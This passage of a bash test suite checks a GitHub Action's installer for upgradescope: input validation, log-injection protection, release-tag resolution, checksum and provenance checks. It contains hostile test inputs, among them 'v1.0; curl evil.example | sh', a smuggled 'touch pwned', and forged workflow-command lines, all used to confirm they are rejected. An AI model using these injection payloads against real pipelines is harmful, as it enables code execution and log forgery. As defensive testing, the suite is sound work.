# TrimStart: \f, \v, U+0085, U+00A0, U+2000-U+200A, U+3000 and the rest, not
# only space and tab) and reads a line that then starts with :: as a
# command. run.sh's own commands start at the line's first character and
# are ::error or ::warning, with properties only from annotations(), whose
# values have : and , escaped.
forged() {
  perl -CSD -0777 -ne '
    for (split /\r\n|\r|\n/) {
      (my $t = $_) =~ s/^\p{White_Space}+//;
      next unless $t =~ /^::/;
      next if $t eq $_ && /^::(?:error|warning)(?: (?:file=[^:,]*,line=\d+,)?title=upgradescope (?:blocker|warning) \([^:,]*\))?::/;
      print "$_\n";
    }' "$1"
}
# inert <file>: the log holds nothing the runner would read as a workflow
# command but run.sh's own: forged finds no line, and no line that is not a
# :: command holds a ##[ (the runner reads that legacy form anywhere in
# one). What forged finds is left in $work/forged.case. This is the security
# property itself, so it holds whichever of the binary's escaping and
# run.sh's "| " prefix keeps a hostile name from starting a line; it fails
# only when neither does.
inert() {
  forged "$1" >"$work/forged.case"
  [ ! -s "$work/forged.case" ] && ! awk '!/^::/ && index($0, "##[") { f = 1 } END { exit !f }' "$1"
}
# sameline <file> <needle>...: one line of the file holds every needle. A
# hostile name that the binary escapes stays on one line, with \n in it.
sameline() {
  local f=$1 line n
  shift
  while IFS= read -r line; do
    for n; do case $line in *"$n"*) ;; *) continue 2 ;; esac; done
    return 0
  done <"$f"
  return 1
}
# expect <name> <want-exit> <want-substring>: checks the last run.
expect() {
  if [ "$code" = "$2" ] && grep -qF -- "$3" "$work/out"; then ok "$1"; else
    echo "(exit $code, want $2 and '$3')" >>"$work/out"
    fail "$1" "$work/out"
  fi
}
# output <name>: the last run's step output <name>.
output() { sed -n "s/^$1=//p" "$rt/output" | tail -n 1; }
# has <name> <file> <substring>
has() { if grep -qF -- "$3" "$2"; then ok "$1"; else fail "$1" "$2"; fi; }
hasnt() { if grep -qF -- "$3" "$2"; then fail "$1" "$2"; else ok "$1"; fi; }
# installed_nothing: the last run put no binary on PATH.
installed_nothing() { [ ! -e "$tmp/upgradescope-bin/upgradescope" ] && [ ! -s "$rt/path" ]; }

# A function defined twice runs its last definition, and the first is dead
# code a reader takes for the real one.
dup=$(sed -n 's/^\([a-z_][a-z0-9_]*\)() {$/\1/p' action/run.sh | sort | uniq -d)
[ -z "$dup" ] && ok "action/run.sh defines each function once" || fail "action/run.sh defines $dup more than once"

# --- input validation -----------------------------------------------------

run install "$work/stub-curl:" INPUT_VERSION='v1.0; curl evil.example | sh'
expect "invalid version is rejected" 1 "invalid version 'v1.0; curl evil.example | sh'"
hasnt "invalid version downloads nothing" "$work/calls" curl
run install "$work/stub-curl:" INPUT_FAIL_ON=error
expect "invalid fail-on is rejected" 1 "invalid fail-on 'error' (want blocker, warning or never)"
run install "$work/stub-curl:" INPUT_TARGET=latest
expect "invalid target is rejected" 1 "invalid target 'latest'"
# A target below the oldest minor the knowledge base covers (1.16) is what
# YAML makes of an unquoted number: target: 1.30 reaches the step as 1.3,
# which would read ready (#237). Refused before anything is downloaded, with
# the pitfall named.
for t in 1.3 1.4 1.5 1.1 1.0 1.15 2.30 0.20; do
  run install "$work/stub-curl:" INPUT_TARGET="$t"
  expect "target $t (below the knowledge base) is rejected" 1 "the oldest Kubernetes minor the knowledge base covers is 1.16"
  hasnt "target $t downloads nothing" "$work/calls" curl
done
run install "$work/stub-curl:" INPUT_TARGET=1.3
expect "target 1.3 says to quote it" 1 'Is this 1.30 written as a YAML number? quote it (target: "1.30")'
for t in 1.15 1.10 1.0 2.3; do
  run install "$work/stub-curl:" INPUT_TARGET="$t"
  hasnt "target $t gets no YAML hint" "$work/out" "YAML number"
done
run install "$work/stub-curl:" INPUT_TARGET=1.9
expect "target 1.9 says to quote it" 1 'Is this 1.90 written as a YAML number? quote it (target: "1.90")'
# Only MAJOR.MINOR: the scan parses a longer or v-prefixed version, the
# Action does not take one.
for t in v1.36 1.36.2 1.x 1.; do
  run install "$work/stub-curl:" INPUT_TARGET="$t"
  expect "target $t is not MAJOR.MINOR" 1 "invalid target '$t' (want a Kubernetes minor version like 1.36, quoted in the workflow"
done
for t in 1.16 1.36 1.016; do
  run install "$work/stub-curl:" INPUT_TARGET="$t"
  expect "target $t is accepted" 0 "upgradescope v9.9.9"
done
run install "$work/stub-curl:" INPUT_ALLOW_INCOMPLETE='true; touch pwned'
expect "invalid allow-incomplete is rejected" 1 "invalid allow-incomplete 'true; touch pwned' (want true or false)"
hasnt "invalid allow-incomplete downloads nothing" "$work/calls" curl
run install "$work/stub-curl:" INPUT_ALLOW_INCOMPLETE=yes
expect "allow-incomplete takes only true or false" 1 "invalid allow-incomplete 'yes' (want true or false)"
run install "$work/stub-curl:" INPUT_PATH=does/not/exist
expect "missing path is rejected" 1 "path 'does/not/exist' does not exist"
run install "$work/stub-curl:" INPUT_PATH=
expect "empty path is rejected" 1 "path is required"
run install "$work/stub-curl:" INPUT_CONFIG=no/such/.upgradescope.yaml
expect "a missing config file is rejected" 1 "config 'no/such/.upgradescope.yaml' is not a file"
hasnt "a missing config file downloads nothing" "$work/calls" curl
run install "$work/stub-curl:" INPUT_CONFIG=action/testdata
expect "a directory as config is rejected" 1 "config 'action/testdata' is not a file"
run install "$work/stub-curl:" INPUT_BASELINE=no/such/report.json
expect "a missing baseline is rejected" 1 "baseline 'no/such/report.json' is not a file"
run install "$work/stub-curl:" INPUT_WRITE_BASELINE=no/such/dir/report.json
expect "write-baseline into a missing directory is rejected" 1 "write-baseline 'no/such/dir/report.json': directory 'no/such/dir' does not exist"
run install "$work/stub-curl:" INPUT_WRITE_BASELINE=action/testdata
expect "a directory as write-baseline is rejected" 1 "write-baseline 'action/testdata' is a directory"

# A value that reaches the log must not start a workflow command of its own
# (#197 AC-05b): its line breaks and % are escaped, so the only line that
# starts with :: is die()'s own ::error. Every input that die() echoes.
nl=$'\n'
for pair in \
  "INPUT_VERSION=v1.0.0${nl}::warning title=FORGED::x" \
  "INPUT_TARGET=1.36${nl}::warning title=FORGED::x" \
  "INPUT_FAIL_ON=never${nl}::add-mask::upgradescope" \
  "INPUT_ALLOW_INCOMPLETE=true${nl}::notice::x" \
  "INPUT_PATH=action/testdata/removed${nl}::error title=FORGED-PATH::x" \
  "INPUT_CONFIG=ci/x.yaml${nl}::notice::x" \
  "INPUT_BASELINE=ci/x.json${nl}::notice::x" \
  "INPUT_WRITE_BASELINE=ci/${nl}::notice::x/y.json"; do
  var=${pair%%=*}
  run install "$work/stub-curl:" "$pair"
  if [ "$code" = 1 ] && [ "$(grep -c '^::' "$work/out")" = 1 ] && grep -q '^::error::upgradescope action: ' "$work/out" &&
    grep -qF '%0A::' "$work/out"; then ok "a line break in $var cannot start a workflow command"; else
    fail "a line break in $var cannot start a workflow command" "$work/out"
  fi
done
run install "$work/stub-curl:" INPUT_TARGET=$'1.36\r::warning::x'
if [ "$(grep -c '^::' "$work/out")" = 1 ] && grep -qF '%0D::warning::x' "$work/out"; then ok "a CR in an input cannot start a workflow command"; else
  fail "a CR in an input cannot start a workflow command" "$work/out"
fi
# % is escaped too, so an input cannot spell %0A for the runner to decode.
run install "$work/stub-curl:" INPUT_TARGET='1.36%0A::set-output name=x::y'
expect "a % in an input is escaped, not decoded by the runner" 1 "invalid target '1.36%250A::set-output name=x::y'"
hasnt "no GITHUB_OUTPUT write for a bad input" "$rt/output" "x="

# --- install ----------------------------------------------------------------

# With no version, an action at a release tag runs that release (#197
# AC-03b): GitHub's latest skips prereleases, so @v0.2.0-rc.2 would
# otherwise run an older stable release's engine and pass what it blocks.
# The ref is this repository's only when github.action_repository says so:
# in a composite action that uses this one, github.action_ref is the outer
# action's ref (actions/runner#2473).
own=ACTION_REPOSITORY=abd-ulbasit/upgradescope
run install "$work/stub-curl:" INPUT_VERSION= "$own" ACTION_REF=v9.9.9 STUB_LATEST=v9.9.4
expect "no version at a release tag ref installs that tag" 0 "installed upgradescope v9.9.9 from $releases/download/v9.9.9/$asset"
has "the default version is logged" "$work/out" "version defaults to the action ref v9.9.9"
hasnt "no version at a tag ref does not ask for the latest release" "$work/calls" "$releases/latest"
run install "$work/stub-curl:" INPUT_VERSION= "$own" ACTION_REF=v9.9.9-rc.1 STUB_LATEST=v9.9.4
expect "no version at a release candidate tag ref installs that tag" 0 "installed upgradescope v9.9.9-rc.1 from $releases/download/v9.9.9-rc.1/$asset"
run install "$work/stub-curl:" INPUT_VERSION=v9.9.9 "$own" ACTION_REF=v9.9.9-rc.1
expect "an explicit version wins over the ref" 0 "installed upgradescope v9.9.9 from $releases/download/v9.9.9/$asset"
for ref in main v0 v9.9 0123456789abcdef v9.9.9-beta.1 "v9.9.9${nl}::x"; do
  run install "$work/stub-curl:" INPUT_VERSION= "$own" ACTION_REF="$ref" STUB_LATEST=v9.9.4
  expect "no version at ref ${ref%%$nl*} installs the latest release" 0 "latest release is v9.9.4"
  hasnt "no version at ref ${ref%%$nl*} is not read as a tag" "$work/out" "defaults to the action ref"
done
run install "$work/stub-curl:" INPUT_VERSION= STUB_LATEST=v9.9.4
expect "no version and no ref installs the latest release" 0 "latest release is v9.9.4"
# Another repository's ref: a wrapper action pinned at its own v9.9.9 must
# not pick this action's v9.9.9.
run install "$work/stub-curl:" INPUT_VERSION= ACTION_REPOSITORY=other/wrapper ACTION_REF=v9.9.9 STUB_LATEST=v9.9.4
expect "a release tag ref of another repository installs the latest release" 0 "installed upgradescope v9.9.4 from $releases/download/v9.9.4/$asset"
hasnt "another repository's ref is not read as this action's release" "$work/out" "defaults to the action ref"
has "another repository's ref is logged as the reason for latest" "$work/out" "the action ref is in 'other/wrapper' (github.action_repository), not abd-ulbasit/upgradescope"
run install "$work/stub-curl:" INPUT_VERSION= ACTION_REF=v9.9.9 STUB_LATEST=v9.9.4
expect "a release tag ref without a repository installs the latest release" 0 "installed upgradescope v9.9.4 from $releases/download/v9.9.4/$asset"
run install "$work/stub-curl:" INPUT_VERSION= ACTION_REPOSITORY=abd-ulbasit/upgradescope-fork ACTION_REF=v9.9.9 STUB_LATEST=v9.9.4
expect "a repository whose name only starts with this one's installs the latest release" 0 "installed upgradescope v9.9.4 from $releases/download/v9.9.4/$asset"
run install "$work/stub-curl:" INPUT_VERSION=latest ACTION_REPOSITORY=other/wrapper ACTION_REF=v9.9.9 STUB_LATEST=v9.9.4
if grep -q '^::warning' "$work/out"; then fail "another repository's release is not compared with latest" "$work/out"; else ok "another repository's release is not compared with latest"; fi
# Owner and repository names are case-insensitive on GitHub.
run install "$work/stub-curl:" INPUT_VERSION= ACTION_REPOSITORY=abd-ulbasit/UpgradeScope ACTION_REF=v9.9.9 STUB_LATEST=v9.9.4
expect "a mixed-case repository name is this repository" 0 "installed upgradescope v9.9.9 from $releases/download/v9.9.9/$asset"

# At a full commit SHA of this repository, the release tag that points at
# it (#197): git ls-remote --tags, an annotated tag peeled to its commit.
# Not a release, or no answer: latest, and one ::warning that says why.
# warned <name> <reason>: the last run installed latest with one warning.
warned() {
  if [ "$code" = 0 ] && grep -qF "latest release is v9.9.4" "$work/out" && [ "$(grep -c '^::warning' "$work/out")" = 1 ] &&
    grep -q "^::warning::version defaults to latest at the action ref .*$2" "$work/out"; then ok "$1"; else fail "$1" "$work/out"; fi
}
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_rc STUB_LATEST=v9.9.4 GIT_DIR="$PWD/.git" GIT_WORK_TREE="$PWD"
expect "no version at a release candidate's commit SHA installs that release" 0 "installed upgradescope v0.2.0-rc.2 from $releases/download/v0.2.0-rc.2/$asset"
has "the release at the SHA is logged" "$work/out" "version defaults to v0.2.0-rc.2, the release at the action ref $sha_rc"
has "the SHA is looked up with git ls-remote --tags" "$work/calls" "ls-remote --tags https://github.com/abd-ulbasit/upgradescope"
has "the lookup gives up on a stalled transfer" "$work/calls" "git -c http.lowSpeedLimit=1000 -c http.lowSpeedTime=30 ls-remote"
hasnt "the lookup does not run in the workspace" "$work/calls" "cwd=$PWD "
has "the lookup runs in its own directory under RUNNER_TEMP" "$work/calls" "cwd=$tmp/upgradescope-tags."
has "repository discovery stops at RUNNER_TEMP" "$work/calls" "ceiling=$tmp gitdir="
has "an inherited GIT_DIR or GIT_WORK_TREE does not reach the lookup" "$work/calls" "gitdir=unset worktree=unset"
hasnt "every tool the lookup runs is on PATH" "$work/out" "command not found"
if compgen -G "$tmp/upgradescope-tags.*" >/dev/null; then fail "the lookup removes its directory"; else ok "the lookup removes its directory"; fi
hasnt "a release at the SHA does not ask for the latest release" "$work/calls" "$releases/latest"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF="$(tr 'a-f' 'A-F' <<<"$sha_rc")" STUB_LATEST=v9.9.4
expect "an upper-case commit SHA finds its release" 0 "installed upgradescope v0.2.0-rc.2 from"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_light STUB_LATEST=v9.9.9
expect "a lightweight release tag's SHA installs that release" 0 "installed upgradescope v9.9.4 from $releases/download/v9.9.4/$asset"
hasnt "a lightweight release tag's SHA does not warn" "$work/out" "::warning"
# The tags at a commit are tried newest first, and the first whose release is
# published wins (#303): a tag exists before its release does, and an older
# candidate at the same commit may be published and verifiable. v9.9.10 is
# tagged at sha_two but has no release; v9.9.9 and v9.9.9-rc.1 do.
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two STUB_LATEST=v9.9.4
expect "a SHA whose newest tag has no release installs the next published one (v9.9.9, not v9.9.10)" 0 "installed upgradescope v9.9.9 from $releases/download/v9.9.9/$asset"
has "...with its provenance verified" "$work/out" "provenance OK: $asset (v9.9.9) was built by abd-ulbasit/upgradescope/.github/workflows/release.yml at refs/tags/v9.9.9"
has "...and logs the version and the newer tag without a release" "$work/out" "version defaults to v9.9.9, the release at the action ref $sha_two (v9.9.10, newer tags at the same commit, have no published release yet)"
has "the unpublished tag is probed with the releases/tags API" "$work/calls" "curl https://api.github.com/repos/abd-ulbasit/upgradescope/releases/tags/v9.9.10"
has "the published tag is probed with the releases/tags API" "$work/calls" "curl https://api.github.com/repos/abd-ulbasit/upgradescope/releases/tags/v9.9.9"
hasnt "the walk stops at the first published release (the older candidate is not probed)" "$work/calls" "releases/tags/v9.9.9-rc.1"
hasnt "a SHA with a published release never asks for the latest release" "$work/calls" "$releases/latest"
hasnt "a SHA with a published release does not warn" "$work/out" "::warning"
[ "$(grep -n 'releases/tags/v9.9.10' "$work/calls" | head -n 1 | cut -d: -f1)" -lt "$(grep -n 'releases/tags/v9.9.9$' "$work/calls" | head -n 1 | cut -d: -f1)" ] &&
  ok "the tags are probed newest first" || fail "the tags are probed newest first" "$work/calls"
# GH_TOKEN, the install step's github.token, authenticates the probe (the
# rate limit GitHub-hosted runners share); without it the request is
# anonymous.
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two GH_TOKEN=stub-token
has "the probe sends the workflow token to api.github.com" "$work/calls" "curl-headers [Accept: application/vnd.github+json][Authorization: Bearer stub-token]"
hasnt "...but not on curl's command line, where other users of a shared runner can read it" "$work/argv" "stub-token"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two
has "the probe is anonymous without a token" "$work/calls" "curl-headers [Accept: application/vnd.github+json]"
hasnt "the probe sends no Authorization header without a token" "$work/calls" "Authorization"
# On GitHub Enterprise Server or GHE.com, github.token belongs to the
# enterprise host and api.github.com answers it 401: the probe is anonymous
# there (and sends the token nowhere it is not valid), so a SHA-pinned
# install still resolves its published tag, with or without gh.
for srv in https://ghes.example.com https://octo.ghe.com; do
  run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two GH_TOKEN=ghes-token GITHUB_SERVER_URL=$srv STUB_API_REJECT_AUTH=1
  expect "$srv: a SHA pin still resolves its published tag (the enterprise token is not sent to api.github.com)" 0 "installed upgradescope v9.9.9 from $releases/download/v9.9.9/$asset"
  hasnt "...the probe sends no Authorization header ($srv)" "$work/calls" "Authorization"
done
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two GH_TOKEN=stub-token GITHUB_SERVER_URL=https://github.com STUB_API_REJECT_AUTH=1
expect "on github.com the workflow token is sent, and a 401 for it is an API error" 1 "cannot tell whether the release for v9.9.10, a tag at the action ref $sha_two, is published"
has "...naming the HTTP status" "$work/out" "failed with HTTP 401)"
# Tags at the commit, none with a published release: a SHA pin asks for that
# version, so latest is no answer, and neither is verify-provenance: false.
for vp in true false; do
  run install "$work/stub-curl:$work/stub-git:$work/stub-go:" INPUT_VERSION= "$own" ACTION_REF=$sha_unpub STUB_LATEST=v9.9.4 INPUT_VERIFY_PROVENANCE=$vp
  expect "a SHA whose only tags have no release fails, naming them, newest first (verify-provenance: $vp)" 1 \
    "the release for v9.9.12-rc.1, v9.9.11, the tag(s) at the action ref $sha_unpub, is not published yet (or its release run failed); nothing was installed. Pin a published release (version: vX.Y.Z), or wait for the release workflow to publish it and re-run"
  hasnt "...without suggesting verify-provenance: false (verify-provenance: $vp)" "$work/out" "verify-provenance"
  hasnt "...without falling back to latest (verify-provenance: $vp)" "$work/calls" "$releases/latest"
  hasnt "...or to a source build (verify-provenance: $vp)" "$work/calls" "go "
  hasnt "...or downloading anything (verify-provenance: $vp)" "$work/calls" "$releases/download/"
  [ "$(grep -c '^::' "$work/out")" = 1 ] && installed_nothing && ok "...and installs nothing, with one error (verify-provenance: $vp)" ||
    fail "...and installs nothing, with one error (verify-provenance: $vp)" "$work/out"
done
# An API answer that is neither 200 nor 404 (a rate limit, an outage) is not
# "unpublished": the step cannot tell, and says so. That includes a 2xx or 3xx
# answer (a 301 after a repository rename or transfer; the probe follows no
# redirect): curl -f exits 0 for it, so only the status can tell it from 200.
for st in 503 301 204; do
  run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two STUB_API_FAIL=$st
  expect "a releases/tags API error ($st) fails: it cannot tell whether v9.9.10 is published" 1 \
    "cannot tell whether the release for v9.9.10, a tag at the action ref $sha_two, is published"
  has "...naming the HTTP status ($st)" "$work/out" "failed with HTTP $st)"
  hasnt "...and does not fall back to latest ($st)" "$work/calls" "$releases/latest"
  hasnt "...and does not ask for checksums.txt instead ($st: not a rate limit)" "$work/calls" "checksums.txt"
  installed_nothing && ok "...and installs nothing ($st)" || fail "...and installs nothing ($st)" "$work/out"
done
# A rate limit (403 or 429; 60 requests an hour for the anonymous probe on
# GitHub Enterprise Server and GHE.com) does not fail the step: whether a
# release is published is then asked of its checksums.txt download, which
# every published release has and which has no such limit. Anywhere the
# probe is rate limited, on github.com or off it.
for st in 403 429; do
  for srv in https://github.com https://ghes.example.com; do
    run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two STUB_API_FAIL=$st GITHUB_SERVER_URL=$srv
    expect "an API rate limit ($st, $srv) falls back to checksums.txt: v9.9.10 is not published, v9.9.9 is" 0 \
      "version defaults to v9.9.9, the release at the action ref $sha_two (v9.9.10, newer tags at the same commit, have no published release yet)"
    has "...the unpublished tag was asked for by its checksums.txt ($st, $srv)" "$work/calls" "curl $releases/download/v9.9.10/checksums.txt"
    has "...and so was the published one ($st, $srv)" "$work/calls" "curl $releases/download/v9.9.9/checksums.txt"
    hasnt "...without the latest release ($st, $srv)" "$work/calls" "$releases/latest"
  done
  run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_unpub STUB_API_FAIL=$st STUB_LATEST=v9.9.4
  expect "an API rate limit ($st) and tags with no release: the not-published failure, not a rate-limit error" 1 \
    "the release for v9.9.12-rc.1, v9.9.11, the tag(s) at the action ref $sha_unpub, is not published yet"
  hasnt "...and no fall back to latest ($st)" "$work/calls" "$releases/latest"
  run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two STUB_API_FAIL=$st STUB_PROBE_FAIL=503
  expect "an API rate limit ($st) and a checksums.txt request that fails too cannot tell, and says both statuses" 1 \
    "failed with HTTP $st, and so did the request for $releases/download/v9.9.10/checksums.txt that stands in for it on a rate limit: HTTP 503)"
  installed_nothing && ok "...and installs nothing ($st, both failed)" || fail "...and installs nothing ($st, both failed)" "$work/out"
  run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two STUB_API_FAIL=$st STUB_PROBE_FAIL=301
  expect "...a redirect that does not end in 200 is no answer either ($st, checksums.txt answers 301)" 1 "HTTP 301)"
done
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_two STUB_API_FAIL=403 STUB_PROBE_FAIL=200
has "...and a checksums.txt that answers 200 says published (the newest tag v9.9.10 is chosen)" "$work/out" "version defaults to v9.9.10, the release at the action ref $sha_two"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_rc_tag STUB_LATEST=v9.9.4
warned "an annotated tag's own object is not the commit it tags" "no release tag"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_float STUB_LATEST=v9.9.4
warned "a SHA with only non-release tags (v0, nightly) installs latest and warns" "no release tag (vX.Y.Z or vX.Y.Z-rc.N) of abd-ulbasit/upgradescope points at it"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_none STUB_LATEST=v9.9.4
warned "an unknown SHA installs latest and warns" "no release tag"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= "$own" ACTION_REF=$sha_rc STUB_LATEST=v9.9.4 STUB_GIT_FAIL=1
warned "a failed lookup installs latest and warns" "git ls-remote --tags https://github.com/abd-ulbasit/upgradescope failed"
if compgen -G "$tmp/upgradescope-tags.*" >/dev/null; then fail "a failed lookup removes its directory"; else ok "a failed lookup removes its directory"; fi
run install "$work/stub-curl:" INPUT_VERSION= "$own" ACTION_REF=$sha_rc STUB_LATEST=v9.9.4
warned "no git to look the SHA up installs latest and warns" "git is not installed"
# Only this repository's SHA is looked up, and only for an unset version.
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION= ACTION_REPOSITORY=other/wrapper ACTION_REF=$sha_rc STUB_LATEST=v9.9.4
expect "another repository's SHA installs the latest release" 0 "installed upgradescope v9.9.4 from"
hasnt "another repository's SHA is not looked up" "$work/calls" "git "
hasnt "another repository's SHA does not warn" "$work/out" "::warning"
run install "$work/stub-curl:$work/stub-git:" INPUT_VERSION=v9.9.9 "$own" ACTION_REF=$sha_rc
expect "an explicit version wins over the SHA" 0 "installed upgradescope v9.9.9 from"
hasnt "an explicit version does not look the SHA up" "$work/calls" "git "
# An explicit latest at a tag ref still floats, and says when that is
# older than the ref's own release.
run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v9.9.9-rc.1 STUB_LATEST=v9.9.4
expect "latest older than the ref's release warns" 0 "::warning::version latest is v9.9.4, older than this action's own release v9.9.9-rc.1"
run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v9.9.9 STUB_LATEST=v9.9.9-rc.1
expect "a release candidate is older than its release" 0 "::warning::version latest is v9.9.9-rc.1, older than this action's own release v9.9.9"
run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v9.9.9-rc.1 STUB_LATEST=v9.9.9
if grep -q '^::warning' "$work/out"; then fail "latest newer than the ref's release does not warn" "$work/out"; else ok "latest newer than the ref's release does not warn"; fi
run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=v9.9.9 STUB_LATEST=v9.9.9
if grep -q '^::warning' "$work/out"; then fail "latest equal to the ref's release does not warn" "$work/out"; else ok "latest equal to the ref's release does not warn"; fi
run install "$work/stub-curl:" INPUT_VERSION=latest "$own" ACTION_REF=main STUB_LATEST=v9.9.4
if grep -q '^::warning' "$work/out"; then fail "a branch ref has no release to compare with" "$work/out"; else ok "a branch ref has no release to compare with"; fi

run install "$work/stub-curl:"
expect "release install verifies the checksum" 0 "sha256 OK: $asset"
has "release install logs the version on one line" "$work/out" "installed upgradescope v9.9.9 from $releases/download/v9.9.9/$asset"
hasnt "release install logs only the first --version line" "$work/out" "commit:"
has "release install puts the binary on GITHUB_PATH" "$rt/path" "$tmp/upgradescope-bin"
[ -x "$tmp/upgradescope-bin/upgradescope" ] && ok "release install extracts the binary" ||
  fail "release install extracts the binary" "$work/out"

run install "$work/stub-curl:" INPUT_VERSION=latest STUB_LATEST=v9.9.9
expect "latest resolves to the newest release tag" 0 "latest release is v9.9.9"
has "latest downloads the resolved tag" "$work/calls" "$releases/download/v9.9.9/checksums.txt"

run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=v9.9.8
expect "checksum mismatch fails closed" 1 "sha256 mismatch for $asset"
[ ! -e "$tmp/upgradescope-bin/upgradescope" ] && [ ! -s "$rt/path" ] && ok "checksum mismatch installs nothing" ||
  fail "checksum mismatch installs nothing" "$work/out"
hasnt "checksum mismatch does not fall back to go install" "$work/calls" "go install"

run install "$work/stub-curl:" INPUT_VERSION=v9.9.7
expect "an archive missing from checksums.txt fails" 1 "checksums.txt for v9.9.7 has no entry for $asset"
run install "$work/stub-curl:" INPUT_VERSION=v9.9.5
expect "a release without checksums.txt fails" 1 "cannot download checksums.txt for v9.9.5"

# No archive. With verify-provenance true (the default) nothing is
# installed, Go or not: a source build cannot be provenance-checked, so a
# fallback to one would let anything that can make the download fail
# install an unverified binary (#244, S1).
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=v9.9.6
expect "no archive with verify-provenance true fails, naming the download error" 1 \
  "cannot download the release archive $releases/download/v9.9.6/$asset (curl: (22) The requested URL returned error: 404); nothing was installed"
has "no archive: the failure says there is no source-build fallback, and how to opt out" "$work/out" \
  "there is no fallback to a source build. Use a published release (https://github.com/abd-ulbasit/upgradescope/releases), or set verify-provenance: false"
hasnt "no archive with verify-provenance true never runs go" "$work/calls" "go "
installed_nothing && ok "no archive with verify-provenance true installs nothing (no binary, no GITHUB_PATH)" ||
  fail "no archive with verify-provenance true installs nothing" "$work/out"
[ "$(grep -c '^::' "$work/out")" = 1 ] && ok "no archive: one error, nothing else" || fail "no archive: one error, nothing else" "$work/out"
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=v9.9.6 INPUT_VERIFY_PROVENANCE=true
expect "no archive with an explicit verify-provenance: true fails" 1 "nothing was installed. verify-provenance is true"
hasnt "no archive with an explicit verify-provenance: true never runs go" "$work/calls" "go "
installed_nothing && ok "no archive with an explicit verify-provenance: true installs nothing" ||
  fail "no archive with an explicit verify-provenance: true installs nothing" "$work/out"
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=latest
expect "an unresolvable latest with verify-provenance true fails, naming the error" 1 \
  "cannot resolve the latest release (got '') (curl: (22) The requested URL returned error: 404); nothing was installed"
hasnt "an unresolvable latest with verify-provenance true never runs go" "$work/calls" "go "
installed_nothing && ok "an unresolvable latest with verify-provenance true installs nothing" ||
  fail "an unresolvable latest with verify-provenance true installs nothing" "$work/out"
# Under --retry, curl's retry warnings come first and its final error last:
# the failure names the final error, once, without the warnings.
run install "$work/stub-curl:$work/stub-go:" STUB_CURL_RETRIES=1
expect "a retried download names curl's final error, after its retry warnings" 1 \
  "cannot download the release archive $releases/download/v9.9.9/$asset (curl: (22) The requested URL returned error: 503); nothing was installed"
hasnt "a retried download's failure leaves out the retry warnings" "$work/out" "Will retry"
[ "$(grep -o 'returned error: 503' "$work/out" | wc -l | tr -d ' ')" = 1 ] &&
  ok "a final error repeated by the retries is named once" || fail "a final error repeated by the retries is named once" "$work/out"
installed_nothing && ok "a retried download that fails installs nothing" || fail "a retried download that fails installs nothing" "$work/out"
if compgen -G "$tmp/upgradescope-*.err" >/dev/null || compgen -G "$tmp/upgradescope-dl.*" >/dev/null; then
  fail "a failed download leaves no scratch files in RUNNER_TEMP" "$work/out"
else ok "a failed download leaves no scratch files in RUNNER_TEMP"; fi

# verify-provenance: false keeps the source-build fallback, with a warning,
# and only with a Go toolchain.
run install "$work/stub-curl:" INPUT_VERSION=v9.9.6 INPUT_VERIFY_PROVENANCE=false
expect "no archive and no Go toolchain fails clearly (verify-provenance: false)" 1 "no Go toolchain to build it from source"
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=v9.9.6 INPUT_VERIFY_PROVENANCE=false
expect "no archive falls back to go install with Go present (verify-provenance: false)" 0 "falling back to go install"
has "the fallback warns that the source build is unverified" "$work/out" \
  "::warning::verify-provenance is false and cannot download the release archive $releases/download/v9.9.6/$asset (curl: (22) The requested URL returned error: 404): building from source with go install, which has no checksums.txt or provenance check"
has "go install builds the requested version" "$work/calls" "go install github.com/abd-ulbasit/upgradescope/cmd/upgradescope@v9.9.6"
has "go install puts GOBIN on GITHUB_PATH" "$rt/path" "$work/gobin"
run install "$work/stub-curl:$work/stub-go:" INPUT_VERSION=latest INPUT_VERIFY_PROVENANCE=false
expect "unresolvable latest falls back to go install (verify-provenance: false)" 0 "falling back to go install"
has "go install builds @latest" "$work/calls" "cmd/upgradescope@latest"
has "the @latest fallback warns too" "$work/out" "::warning::verify-provenance is false and cannot resolve the latest release"

run install "$work/real:$work/stub-curl:" INPUT_VERSION=preinstalled
expect "preinstalled uses the binary on PATH" 0 "using $work/real/upgradescope: upgradescope "
hasnt "preinstalled logs only the first --version line" "$work/out" "registry date:"
hasnt "preinstalled downloads nothing" "$work/calls" curl
run install "$work/stub-curl:" INPUT_VERSION=preinstalled
expect "preinstalled without a binary fails" 1 "no upgradescope on PATH"

# --- provenance -------------------------------------------------------------

# checksums.txt comes from the same release as the archive, so it shows the
# archive is intact, not that the release workflow built it: anything that
